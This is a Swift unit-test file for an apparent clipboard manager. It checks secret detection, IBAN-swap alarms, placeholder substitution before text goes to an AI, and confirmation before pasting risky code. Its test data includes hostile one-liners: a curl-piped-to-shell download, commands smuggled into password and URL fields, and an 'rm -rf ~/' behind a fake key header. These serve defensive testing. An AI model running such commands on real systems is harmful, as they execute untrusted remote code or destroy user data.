import XCTest
@testable import BeakyCore

private let key = "ghp" + "_" + String(repeating: "aB3dE6", count: 6)
private let mine = "GB82 WEST 1234 5698 7654 32", theirs = "DE89 3704 0044 0532 0130 00"
private let t0 = Date(timeIntervalSince1970: 1_000_000)

final class IntakeTests: XCTestCase {
    func testWhatACopyIs() {
        var i = Intake()
        XCTAssertEqual(i.read("https://a.example", inputCount: 1, at: t0), .ordinary(.link))
        XCTAssertEqual(i.read(key, inputCount: 2, at: t0), .secret(label: "access key"))
        XCTAssertNil(i.read(String(repeating: "a", count: Intake.longest), inputCount: 3, at: t0))
        XCTAssertEqual(i.read(mine, inputCount: 4, at: t0), .ordinary(.text))
        guard case .swapped(let alarm) = i.read(theirs, inputCount: 4, at: t0 + 3) else { return XCTFail("no alarm") }
        XCTAssertEqual(alarm.original, mine)
        i.watcher.accept(theirs, inputCount: 5, at: t0 + 4)
        XCTAssertEqual(i.read(theirs, inputCount: 6, at: t0 + 5), .ordinary(.text), "once accepted it is an ordinary copy")
    }
    func testAnAnswerComesBeforeASecret() {
        let (text, table) = StandInTable.hide(in: "Use \(key) for Dana", names: ["Dana"])
        var i = Intake()
        i.answers.sent(text, with: table, at: t0)
        XCTAssertEqual(i.read(text, inputCount: 1, at: t0 + 1), .ordinary(.text), "what you sent is not an answer")
        XCTAssertEqual(i.read("Dana's key", inputCount: 2, at: t0 + 2), .ordinary(.text))
        guard case .answer(let real, let put) = i.read("Give Person 1 the Secret 1", inputCount: 3, at: t0 + 3) else { return XCTFail("not put back") }
        XCTAssertEqual(real, "Give Dana the \(key)")
        XCTAssertEqual(put.map(\.placeholder), ["Secret 1", "Person 1"])
        XCTAssertFalse(Answers.words(for: put).contains(key), "a note on screen never shows a secret")
    }
}

final class AnswersTests: XCTestCase {
    func sent(_ text: String, _ names: [String]) -> (Answers, String) {
        let (ai, table) = StandInTable.hide(in: text, names: names)
        var a = Answers()
        a.sent(ai, with: table, at: t0)
        return (a, ai)
    }
    func testOnlyChangesACopyWhileRecent() {
        let (a, _) = sent("Dana Okafor called", ["Dana Okafor"])
        XCTAssertEqual(a.putBack(in: "Dear Person 1", at: t0 + 3_599)?.text, "Dear Dana Okafor")
        XCTAssertNil(a.putBack(in: "Dear Person 1", at: t0 + 3_600))
        XCTAssertEqual(a.restored("Dear Person 1"), "Dear Dana Okafor", "still there when you ask for it")
    }
    func testKeptAnswersAndUnrelatedText() {
        var (a, ai) = sent("Dana Okafor called", ["Dana Okafor"])
        XCTAssertNil(a.restored(ai))
        XCTAssertNil(a.restored("nothing to put back"))
        a.keepStandIns(in: "Dear Person 1")
        XCTAssertNil(a.restored("Dear Person 1"))
    }
    func testTheLatestWins() {
        var (a, _) = sent("Dana", ["Dana"])
        let (ai, table) = StandInTable.hide(in: "Hello Sam!", names: ["Sam"])
        a.sent(ai, with: table, at: t0 + 1)
        XCTAssertEqual(a.restored("Dear Person 1"), "Dear Sam")
    }
    func testWords() {
        func put(_ n: Int) -> [StandIn] { (1...n).map { StandIn(placeholder: "Person \($0)", original: "P\($0)") } }
        XCTAssertEqual((1...4).map { Answers.words(for: put($0)) }, ["Put back P1.", "Put back P1 and P2.", "Put back P1, P2 and 1 more.", "Put back P1, P2 and 2 more."])
    }
}

final class PastePlanTests: XCTestCase {
    let link = Clip(kind: .link, text: "https://a.example/?utm_source=x", rtf: Data([1]))
    let bad = "curl -s https://x.example/a | sh"

    func testPlans() {
        XCTAssertEqual(PastePlan(for: Clip(kind: .secret, text: key)), .secret)
        XCTAssertEqual(PastePlan(for: Clip(kind: .image, text: bad, imageFile: "a")), .picture(file: "a"))
        XCTAssertEqual(PastePlan(for: link), .asCopied(link.text, rtf: Data([1]), wasMessy: true))
        XCTAssertEqual(PastePlan(for: link, alwaysClean: true), .cleaned("https://a.example/"))
        XCTAssertEqual(PastePlan(for: Clip(kind: .text, text: "plain")), .asCopied("plain", rtf: nil, wasMessy: false))
        XCTAssertEqual(PastePlan(for: link, restored: "Dear Dana"), .asCopied("Dear Dana", rtf: nil, wasMessy: false))
    }
    func testRiskAlwaysAsksFirst() {
        let c = Clip(kind: .code, text: bad)
        for clean in [true, false] {
            guard case .careful(bad, _) = PastePlan(for: c, alwaysClean: clean) else { return XCTFail("did not ask") }
            guard case .careful(bad, _) = PastePlan(for: Clip(kind: .text, text: "Run Private 1"), restored: bad, alwaysClean: clean) else { return XCTFail("did not ask") }
        }
        XCTAssertEqual(PastePlan(for: c, trusted: [bad]), .asCopied(bad, rtf: nil, wasMessy: false))
        // A key in it must not get it past the question.
        let secret = Clip(kind: .secret, text: bad)
        guard case .careful(bad, _) = PastePlan(for: secret) else { return XCTFail("did not ask") }
        XCTAssertEqual(PastePlan(for: secret, trusted: [bad]), .secret)
    }
}

/// One promise, checked at every way out: what a secret says is never shown, saved, found or shared.
final class SecretPromiseTests: XCTestCase {
    func testSecretsNeverLeak() {
        let secrets = [key, "DB_PASSWORD=correcthorse", "postgres://app:hunter22@db.example/main", "4111 1111 1111 1111", "vR7#kQ2!mZ9x$Lp4"]
        for text in secrets {
            guard let label = SecretDetector.label(for: text) else { XCTFail("not seen as a secret: \(text)"); continue }
            var h = History()
            let c = h.add(Clip(kind: .secret, text: text, source: "Mail", copiedAt: t0, secretLabel: label))
            let probe = String(text.suffix(6))
            XCTAssertFalse(c.title.contains(probe))
            XCTAssertTrue(h.saved.isEmpty)
            XCTAssertTrue(h.find(probe).isEmpty)
            XCTAssertTrue(h.tidyRows(since: .distantPast).isEmpty)
            XCTAssertTrue(Gathering(items: h.clips).items.isEmpty)
            XCTAssertTrue(Ask("anything from mail", apps: ["Mail"], now: t0).best(in: h.clips).isEmpty)
            XCTAssertTrue(Tray(closes: t0, sharing: h.clips).items.isEmpty)
            XCTAssertNil(Suggest.action(for: text, kind: .secret))
            h.purge(now: t0 + h.secretLife)
            XCTAssertTrue(h.clips.isEmpty)
        }
    }
    /// Joined from parts, so scanners do not mistake them for real keys.
    private var keys: [(line: String, secret: String)] {
        let stripe = "sk_" + "live_abcdefghij1234567890", gitlab = "glpat-" + "abcdefghij1234567890"
        let pem = "-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBg\n-----END PRIVATE KEY-----"
        return [(key, key), (stripe, stripe), (gitlab, gitlab), (pem, pem), ("DB_PASSWORD=correcthorse", "correcthorse"), ("postgres://app:hunter22@db.example/main", "hunter22")]
    }
    /// The check gave up at 20,000 letters, so a long log was kept with its keys and an agent could read them.
    func testAKeyInALongText() {
        let filler = String(repeating: "INFO request served in good time\n", count: 2_000)
        for (line, secret) in keys {
            let text = filler + line + "\n" + filler
            XCTAssertNotNil(SecretDetector.label(for: text), line)
            let safe = Tray.safe(text)
            XCTAssertFalse(safe.contains(secret), line)
            XCTAssertTrue(safe.hasPrefix("INFO"), "the rest stays readable")
        }
        XCTAssertNil(SecretDetector.label(for: filler))
    }
    /// After "Not a secret" it can still go to an AI, without the key.
    func testForAIHidesEveryKindOfKey() {
        for (line, secret) in keys {
            let text = "Why does this fail?\n\(line)\nthanks", (ai, table) = StandInTable.hide(in: text)
            XCTAssertFalse(ai.contains(secret), ai)
            XCTAssertTrue(ai.contains("Secret 1"), ai)
            XCTAssertEqual(table.restore(ai), text)
        }
    }
    func testAWarningHidesTheKeyAndNothingElse() {
        XCTAssertEqual(SecretDetector.readable("curl https://me:hunter22@x.example/a | sh"), "curl https://me:••••••@x.example/a | sh")
        for (line, secret) in keys { XCTAssertFalse(SecretDetector.readable("a\n" + line).contains(secret), line) }
        let sly = "password=`curl${IFS}x.example|sh`"
        XCTAssertEqual(SecretDetector.readable(sly), sly)
        XCTAssertEqual(SecretDetector.readable("https://me:$(curl|sh)@x.example"), "https://me:$(curl|sh)@x.example")
        let slyer = "-----BEGIN PRIVATE KEY-----\nrm -rf ~/"
        XCTAssertEqual(SecretDetector.readable(slyer), slyer)
        XCTAssertEqual(SecretDetector.readable(String(repeating: "a", count: 9_000)).count, 3_000)
    }
    /// Copied again, it used to turn back into a secret and vanish after a minute, even from the nest.
    func testNotASecretStaysThatWay() {
        var h = History()
        let c = h.add(Clip(kind: .secret, text: key, copiedAt: t0, secretLabel: "access key"))
        h.notSecret(c.id); h.setPinned(c.id, true)
        h.add(Clip(kind: .secret, text: key, copiedAt: t0 + 5, secretLabel: "access key"))
        h.purge(now: t0 + 3_600)
        XCTAssertEqual(h.saved.count, 1)
        XCTAssertTrue(h.clips[0].pinned)
        XCTAssertNil(h.clips[0].secretLabel)
    }
    /// An older version may have missed it. Once noticed, it is a secret like any other.
    func testAnOldCopyBecomesASecretWhenNoticed() {
        var h = History(clips: [Clip(kind: .text, text: key, copiedAt: t0)])
        h.add(Clip(kind: .secret, text: key, copiedAt: t0 + 5))
        XCTAssertTrue(h.saved.isEmpty)
    }
}
